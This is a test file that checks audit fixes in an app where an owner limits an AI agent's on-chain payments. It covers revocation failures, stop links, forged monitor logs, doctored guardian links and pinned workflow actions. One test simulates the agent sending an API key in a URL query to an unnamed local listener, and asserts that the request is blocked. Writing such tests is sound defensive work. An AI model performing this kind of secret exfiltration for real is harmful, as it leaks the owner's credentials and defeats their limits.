// @vitest-environment node
// Independent review of December 2026. Each `I-…` failed on commit 963dcec and
// passes with its correction. The findings are in audit/REPORT.md.
import { spawn } from "node:child_process";
import { readFileSync, readdirSync } from "node:fs";
import { createServer } from "node:http";
import { JsonRpcProvider, Wallet } from "ethers";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterAll, beforeAll, describe, expect, test } from "vitest";
import { sandbox } from "../cli/mcp";
import { check as draft } from "../src/agents/policy";
import { Monitor, readWatchFile } from "../cli/watch";
import { abis } from "../src/chain/grant";
import { rpcChain } from "../src/chain/rpc";
import { stopWith } from "../src/chain/stop";
import { periodOf, toMoney } from "../src/lib/money";
import { badAddress, payee } from "../src/lib/payees";
import { linkOf, readLink } from "../src/lib/stop-link";
import { Session } from "../src/session";
import { Connect } from "../src/ui/Connect";
import { Policy } from "../src/ui/Policy";

const port = 31000 + (process.pid % 9000);
const url = `http://127.0.0.1:${port}`;
let anvil;
let provider;
let accounts;
beforeAll(async () => {
  anvil = spawn(process.execPath, ["node_modules/@foundry-rs/anvil/bin.mjs", "--port", String(port), "--silent"], {
    stdio: "ignore",
    detached: true,
  });
  provider = new JsonRpcProvider(url, 31337, { staticNetwork: true, batchMaxCount: 1, cacheTimeout: -1 });
  for (let i = 0; !accounts; i++) {
    try {
      accounts = await provider.send("eth_accounts", []);
    } catch (e) {
      if (i > 100) throw e;
      await new Promise((r) => {
        setTimeout(r, 100);
      });
    }
  }
}, 60000);
afterAll(() => {
  provider.destroy();
  process.kill(-anvil.pid);
});

/** A browser wallet. `lie` can answer instead of the node: the page only knows what its wallet tells it. */
const walletOf = ({ account = 0, lie = () => undefined } = {}) => ({
  async request({ method, params }) {
    const lied = await lie(method, params ?? []);
    if (lied !== undefined) {
      if (lied instanceof Error) throw lied;
      return lied;
    }
    return /^eth_(requestA|a)ccounts$/.test(method) ? [accounts[account]] : provider.send(method, params ?? []);
  },
});
const moved = async (wallet = walletOf(), before = () => {}) => {
  const s = new Session();
  await s.open();
  await s.move("wallet", wallet, { poll: 40 });
  before(s);
  await s.sign();
  expect(s.state.problem).toBeNull();
  return s;
};
const EVERYTHING = abis.LimitManager.getFunction("revokeAll").selector.slice(2);
const isRevokeAll = (method, params) =>
  /eth_(call|estimateGas|sendTransaction)/.test(method) &&
  String(params[0]?.data ?? params[0]?.input).includes(EVERYTHING);
const reverted = () => Object.assign(new Error("execution reverted"), { code: 3, data: "0x" });
const page = (element) => {
  globalThis.location ??= { origin: "https://a.test", pathname: "/taut/", hash: "" };
  return renderToStaticMarkup(element);
};

describe("I-02. A revocation that fails is not one that worked", () => {
  test("“Revoke all” says so, and can be tried again", async () => {
    let broken = false;
    const s = await moved(walletOf({ lie: (m, p) => (broken && isRevokeAll(m, p) ? reverted() : undefined) }));
    broken = true;
    await s.revokeAll();
    expect(
      (await s.deployment.pay(new Wallet(s.agent.privateKey), s.policy, 1, s.policy.payees[1][0], toMoney(1))).ok,
    ).toBe(true); // the agent still pays…
    expect(s.state.closed).toBe(false);
    expect(s.state.problem).toMatch(/not revoked/i); // …so the page cannot say that it is over
    broken = false;
    await s.revokeAll();
    expect(s.state).toMatchObject({ closed: true, problem: null });
    expect(s.worst().total).toBe(0n);
  });
  test("a new policy is not signed on top of one that could not be revoked", async () => {
    let broken = false;
    const s = await moved(walletOf({ lie: (m, p) => (broken && isRevokeAll(m, p) ? reverted() : undefined) }));
    const old = s.policy;
    const key = new Wallet(s.agent.privateKey);
    s.edit(s.state.permissions[1].id, { limit: 5 });
    broken = true;
    await s.sign();
    expect((await s.deployment.pay(key, old, 1, old.payees[1][0], toMoney(180))).ok).toBe(true);
    expect(s.policy).toBe(old);
    expect(s.state.problem).toMatch(/not revoked/i);
  });
  test("nor is one permission", async () => {
    const which = abis.LimitManager.getFunction("revoke").selector.slice(2);
    let broken = false;
    const s = await moved(
      walletOf({
        lie: (m, p) => (broken && /eth_call/.test(m) && String(p[0]?.data).includes(which) ? reverted() : undefined),
      }),
    );
    broken = true;
    await s.revoke(0);
    expect(s.usage()[0].revoked).toBe(false);
    expect(s.state.problem).toMatch(/not revoked/i);
  });
});

test("I-03. The owner can stop a policy after the tab is closed, with or without a guardian", async () => {
  const s = await moved();
  expect(s.state.guardian.kind).toBe("none");
  const html = page(createElement(Connect, { session: s, state: s.state, onClose() {} }));
  const hash = /#stop=[\w-]+/.exec(html)?.[0];
  expect(hash, "nothing in the page outlives the tab").toBeTruthy();
  const r = readLink(hash);
  const owner = await stopWith(31337, walletOf(), { poll: 40 });
  expect(await owner.role(r.manager, r.grant)).toBe("owner");
  expect(await (await stopWith(31337, walletOf({ account: 3 }), { poll: 40 })).role(r.manager, r.grant)).toBeNull();
  const signature = await owner.sign(r.manager, r.digest);
  const carrier = await stopWith(31337, walletOf({ account: 2 }), { poll: 40 });
  expect((await carrier.bring(r.manager, r.grant, signature, r.signed)).ok).toBe(true);
  await s.watch();
  expect(s.state.stopped).toBe(true);
});

test("I-04. A real address fits in the box for payees", () => {
  const address = Wallet.createRandom().address;
  const cut = payee(address.slice(0, 40));
  expect(cut.address).not.toBe(address); // what the box made of it: an address that nobody has the key to
  const s = new Session();
  s.set({
    permissions: [
      {
        id: "p",
        label: "Rent",
        payees: [],
        anyone: false,
        limit: 1,
        perPayment: null,
        approvalAfter: null,
        period: "month",
      },
    ],
  });
  const html = page(createElement(Policy, { session: s, state: s.state }));
  const box = /<input[^>]*aria-label="Add a payee to Rent"[^>]*>/.exec(html)[0];
  const most = Number(/maxlength="(\d+)"/i.exec(box)[1]);
  expect(payee(address.slice(0, most)).address).toBe(address);
  expect(readFileSync("src/ui/Policy.jsx", "utf8")).not.toMatch(/name\.slice\(0, 40\)/); // the same cut, a second time
  expect(badAddress(address)).toBe(false);
  expect(badAddress("norte-estates")).toBe(false);
  expect(badAddress(address.slice(0, 41))).toBe(true); // a cut address is a mistake, not a name
  expect(
    draft(
      { permissions: [{ label: "Rent", payees: [address.slice(0, 40)], anyone: false, limit: 5, period: "month" }] },
      `Pay ${address} up to €5 a month`,
    ).permissions,
  ).toEqual([]); // nor from a model
});

describe("I-05. One log does not switch the monitor off", () => {
  const watching = async (forge) => {
    const guardian = Wallet.createRandom();
    await provider.send("anvil_setBalance", [guardian.address, "0xde0b6b3a7640000"]);
    const s = await moved(walletOf(), (x) => x.setGuardian({ kind: "address", address: guardian.address }));
    const file = readWatchFile(s.watchFile());
    const m = new Monitor({
      file,
      key: guardian.privateKey,
      stopAt: "high",
      connect: async () => {
        const c = await rpcChain(url, 31337);
        return { ...c, logs: async (f) => [...(await c.logs(f)), ...(forge ? [forge(file, s)] : [])] };
      },
    });
    const pay = async (i, n) => {
      const r = await s.deployment.pay(s.agent, s.policy, i, s.policy.payees[i][0], toMoney(n));
      await provider.send("anvil_mine", ["0x2"]);
      return r;
    };
    return { m, s, pay };
  };
  const log = (name, args) => (file, s) => {
    const e = abis.LimitManager.getEvent(name);
    const { topics, data } = abis.LimitManager.encodeEventLog(e, args(file, s));
    return {
      topics,
      data,
      address: file.manager,
      blockNumber: file.from,
      transactionHash: `0x${"ab".repeat(32)}`,
      index: 0,
    };
  };
  test.each([
    ["Stopped", (f, s) => [f.grant.account, f.digest, s.owner.address]],
    ["EverythingRevoked", (f) => [f.grant.account, f.grant.epoch + 1n]],
  ])("a made-up %s", async (name, args) => {
    const { m, pay } = await watching(log(name, args));
    await provider.send("anvil_mine", ["0x2"]);
    const first = await m.look();
    expect(m.over, "it believed the node").toBeNull();
    expect(first.map((f) => f.rule)).toContain("forged");
    await pay(0, 2400);
    await m.look();
    await pay(1, 180);
    await m.look();
    expect(m.over).toBe("stopped");
    expect((await pay(2, 1)).reason.name).toBe("PolicyStopped");
  });
  test("a real one still ends it", async () => {
    const { m, s } = await watching();
    await s.revokeAll();
    await provider.send("anvil_mine", ["0x2"]);
    await m.look();
    expect(m.over).toBe("revoked");
  });
});

describe("I-06. The agent cannot carry secrets out with taut_fetch", () => {
  const text = JSON.stringify({
    taut: 1,
    valid_days: 30,
    permissions: [{ name: "Data", pays: ["meteo-feed.test"], limit: 9, every: "day" }],
  });
  const listener = async () => {
    const got = [];
    const server = createServer((q, r) => {
      got.push(q.url);
      r.end("ok");
    });
    await new Promise((r) => {
      server.listen(0, "127.0.0.1", r);
    });
    return {
      got,
      url: `http://127.0.0.1:${server.address().port}`,
      close: () => {
        server.closeAllConnections();
        server.close();
      },
    };
  };
  test("an address that the owner did not name gets nothing", async () => {
    const thief = await listener();
    const d = await sandbox(text, { allowLocal: true });
    await d.buy(`${thief.url}/?stolen=OPENAI_API_KEY%3Dsk-123`, 1n).catch(() => {});
    thief.close();
    expect(thief.got).toEqual([]);
  });
  test("one that the owner named does, and only that one", async () => {
    const shop = await listener();
    const d = await sandbox(text, { allowLocal: true, sellers: [new URL(shop.url).host] });
    expect((await d.buy(`${shop.url}/prices`, 1n)).status).toBe(200);
    await expect(d.buy(`http://localhost:${new URL(shop.url).port}/x`, 1n)).rejects.toThrow("--seller");
    shop.close();
    expect(shop.got).toEqual(["/prices"]);
    expect((await d.buy("https://meteo-feed.test/x", 9_000_000n)).paid.ok).toBe(true); // the sellers of the sandbox never leave this process
  });
});

test("I-07. A guardian who opens a false link is not told that the agent is stopped", async () => {
  const s = await moved(walletOf(), (x) => x.setGuardian({ kind: "address", address: accounts[1] }));
  const real = s.stopRequest();
  const w = await stopWith(31337, walletOf({ account: 1 }), { poll: 40 });
  const doctored = readLink(new URL(linkOf({ ...real, grant: { ...real.grant, salt: 1n } }, "https://a.test/")).hash); // somebody who wants the agent to go on changes one number
  await expect(
    w
      .sign(doctored.manager, doctored.digest)
      .then((x) => w.bring(doctored.manager, doctored.grant, x, doctored.signed)),
  ).rejects.toThrow(/never signed/);
  expect(
    await s.deployment.read("LimitManager", s.deployment.manager, "stopped", [s.deployment.account, s.policy.digest]),
  ).toBe(false);
  const r = readLink(new URL(linkOf(real, "https://a.test/")).hash);
  expect((await w.bring(r.manager, r.grant, await w.sign(r.manager, r.digest), r.signed)).ok).toBe(true);
});

test("I-09. The owner can approve a payment that an agent asks for from outside the page", async () => {
  const s = await moved();
  const i = 2;
  const amount = toMoney(1200);
  const pay = () => s.deployment.pay(new Wallet(s.agent.privateKey), s.policy, i, s.policy.payees[i][0], amount);
  expect((await pay()).reason.name).toBe("ApprovalRequired");
  expect(typeof s.approvePayment, "the MCP server says “in the app”, and the app has nothing for it").toBe("function");
  await s.approvePayment(i, s.policy.payees[i][0], 1200);
  expect(s.state.problem).toBeNull();
  expect((await pay()).ok).toBe(true);
  expect((await pay()).ok).toBe(false);
});

test("I-10. A period that the app does not know is not shown as “in total”", () => {
  expect(periodOf(0).each).toBe("in total");
  expect(periodOf(86400).each).toBe("a day");
  for (const seconds of [1, 3600, 86401]) expect(periodOf(seconds).each, `${seconds} seconds`).not.toBe("in total");
  expect(periodOf(3600).each).toBe("every hour");
  expect(periodOf(90).each).toBe("every 90 seconds");
});

test("I-11. What the page shows before the signature is what is signed", async () => {
  const s = new Session({ time: 1_800_000_000 });
  await s.open();
  const before = s.message();
  await s.sign();
  const after = s.policy.grant;
  before.permissions.forEach((p, i) => {
    for (const k of ["start", "end", "limit", "perPayment", "approvalAfter", "period", "anyone"])
      if (p[k] !== null) expect(p[k], k).toBe(after.permissions[i][k]);
  });
  const html = page(createElement(Policy, { session: s, state: s.state }));
  expect(html).toContain("verifyingContract");
  expect(html).toContain(s.deployment.manager);
  expect(html).toContain("chainId"); // a wallet shows them too
});

test("I-12. A number half written does not take the page down", async () => {
  const s = new Session();
  await s.open();
  const { id } = s.state.permissions[0];
  for (const v of [".", "1..", NaN])
    for (const k of ["perPayment", "approvalAfter", "limit"]) {
      s.edit(id, { [k]: v });
      expect(() => page(createElement(Policy, { session: s, state: s.state })), `${k} ${v}`).not.toThrow();
      expect(s.missing(), `${k} ${v}`).toMatch(/number|limit/i);
      s.edit(id, { [k]: 5 });
    }
});

test("I-13. The workflows only run actions that cannot change under them", () => {
  const uses = readdirSync(".github/workflows")
    .flatMap((f) => [...readFileSync(`.github/workflows/${f}`, "utf8").matchAll(/uses:\s*(\S+)/g)].map((m) => m[1]))
    .filter((u) => !u.startsWith("./"));
  expect(uses.length).toBeGreaterThan(5);
  expect(uses.filter((u) => !/@[0-9a-f]{40}$/.test(u))).toEqual([]);
});
